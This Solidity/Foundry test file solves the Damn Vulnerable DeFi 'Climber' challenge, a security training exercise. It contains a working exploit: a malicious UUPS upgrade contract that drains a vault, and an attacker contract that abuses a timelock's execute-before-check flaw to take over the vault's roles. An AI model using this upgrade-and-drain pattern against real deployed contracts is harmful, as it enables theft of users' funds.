// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {ClimberVault} from "dvd/climber/ClimberVault.sol";
import {ClimberTimelock, CallerNotTimelock, PROPOSER_ROLE, ADMIN_ROLE} from "dvd/climber/ClimberTimelock.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {DamnValuableToken} from "dvd/DamnValuableToken.sol";
import {UUPSUpgradeable} from "@openzeppelin/contracts-upgradeable/proxy/utils/UUPSUpgradeable.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/**
 * Malicious UUPS implementation. When the proxy is upgraded to this impl via
 * `upgradeToAndCall`, its `sweep` function runs in the proxy's storage context
 * (delegatecall) and drains the vault's entire token balance to `recovery`.
 * It is a valid UUPS target (proxiableUUID + _authorizeUpgrade from OZ).
 */
contract MaliciousVault is UUPSUpgradeable {
    function sweep(address token, address recovery) external {
        IERC20(token).transfer(recovery, IERC20(token).balanceOf(address(this)));
    }

    function _authorizeUpgrade(address) internal override {}
}

/**
 * Attacker helper. Holds the 4-action batch in storage so the exact same bytes
 * are used for both `execute` (via this contract) and the re-entrant `schedule`,
 * guaranteeing an identical operation id.
 */
contract ClimberAttacker {
    ClimberTimelock private immutable timelock;
    address private immutable vault;
    address private immutable maliciousImpl;
    address private immutable token;
    address private immutable recovery;

    address[] private targets;
    uint256[] private values;
    bytes[] private dataElements;
    bytes32 private constant SALT = bytes32(uint256(0xC0FFEE));

    constructor(
        ClimberTimelock _timelock,
        address _vault,
        address _maliciousImpl,
        address _token,
        address _recovery
    ) {
        timelock = _timelock;
        vault = _vault;
        maliciousImpl = _maliciousImpl;
        token = _token;
        recovery = _recovery;
    }

    function attack() external {
        // Action 1: set delay to 0 (caller is the timelock during execute => allowed)
        targets.push(address(timelock));
        values.push(0);
        dataElements.push(abi.encodeCall(ClimberTimelock.updateDelay, (0)));

        // Action 2: grant PROPOSER_ROLE to this helper (timelock self-admins ADMIN_ROLE)
        targets.push(address(timelock));
        values.push(0);
        dataElements.push(
            abi.encodeWithSignature("grantRole(bytes32,address)", PROPOSER_ROLE, address(this))
        );

        // Action 3: upgrade the vault to a malicious impl and sweep all DVT to recovery
        targets.push(vault);
        values.push(0);
        dataElements.push(
            abi.encodeWithSignature(
                "upgradeToAndCall(address,bytes)",
                maliciousImpl,
                abi.encodeCall(MaliciousVault.sweep, (token, recovery))
            )
        );

        // Action 4: call back into this helper to schedule the very same batch.
        // By now delay==0 and we hold PROPOSER_ROLE, so it becomes ReadyForExecution
        // immediately and the post-loop state check in `execute` passes.
        targets.push(address(this));
        values.push(0);
        dataElements.push(abi.encodeCall(ClimberAttacker.scheduleSelf, ()));

        timelock.execute(targets, values, dataElements, SALT);
    }

    function scheduleSelf() external {
        timelock.schedule(targets, values, dataElements, SALT);
    }
}

contract ClimberChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address proposer = makeAddr("proposer");
    address sweeper = makeAddr("sweeper");
    address recovery = makeAddr("recovery");

    uint256 constant VAULT_TOKEN_BALANCE = 10_000_000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 0.1 ether;
    uint256 constant TIMELOCK_DELAY = 60 * 60;

    ClimberVault vault;
    ClimberTimelock timelock;
    DamnValuableToken token;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - mirrors test/climber/Climber.t.sol setUp
     */
    function setUp() public {
        startHoax(deployer);
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        vault = ClimberVault(
            address(
                new ERC1967Proxy(
                    address(new ClimberVault()),
                    abi.encodeCall(ClimberVault.initialize, (deployer, proposer, sweeper))
                )
            )
        );

        timelock = ClimberTimelock(payable(vault.owner()));

        token = new DamnValuableToken();
        token.transfer(address(vault), VAULT_TOKEN_BALANCE);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(vault.getSweeper(), sweeper);
        assertGt(vault.getLastWithdrawalTimestamp(), 0);
        assertNotEq(vault.owner(), address(0));
        assertNotEq(vault.owner(), deployer);
        assertEq(timelock.delay(), TIMELOCK_DELAY);
        vm.expectRevert(CallerNotTimelock.selector);
        timelock.updateDelay(uint64(TIMELOCK_DELAY + 1));
        assertTrue(timelock.hasRole(PROPOSER_ROLE, proposer));
        assertTrue(timelock.hasRole(ADMIN_ROLE, deployer));
        assertTrue(timelock.hasRole(ADMIN_ROLE, address(timelock)));
        assertEq(token.balanceOf(address(vault)), VAULT_TOKEN_BALANCE);
    }

    /**
     * EXPLOIT — C-C: execute() runs the call batch before the readiness check,
     * so a single unprivileged execute() takes over the timelock and vault.
     */
    function test_climber() public checkSolvedByPlayer {
        console.log("vault DVT before:   ", token.balanceOf(address(vault)) / 1e18);
        console.log("recovery DVT before:", token.balanceOf(recovery) / 1e18);

        MaliciousVault maliciousImpl = new MaliciousVault();
        ClimberAttacker attacker = new ClimberAttacker(
            timelock, address(vault), address(maliciousImpl), address(token), recovery
        );
        attacker.attack();

        console.log("vault DVT after:    ", token.balanceOf(address(vault)) / 1e18);
        console.log("recovery DVT after: ", token.balanceOf(recovery) / 1e18);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - mirrors challenge _isSolved
     */
    function _isSolved() private view {
        assertEq(token.balanceOf(address(vault)), 0, "Vault still has tokens");
        assertEq(token.balanceOf(recovery), VAULT_TOKEN_BALANCE, "Not enough tokens in recovery account");
    }
}
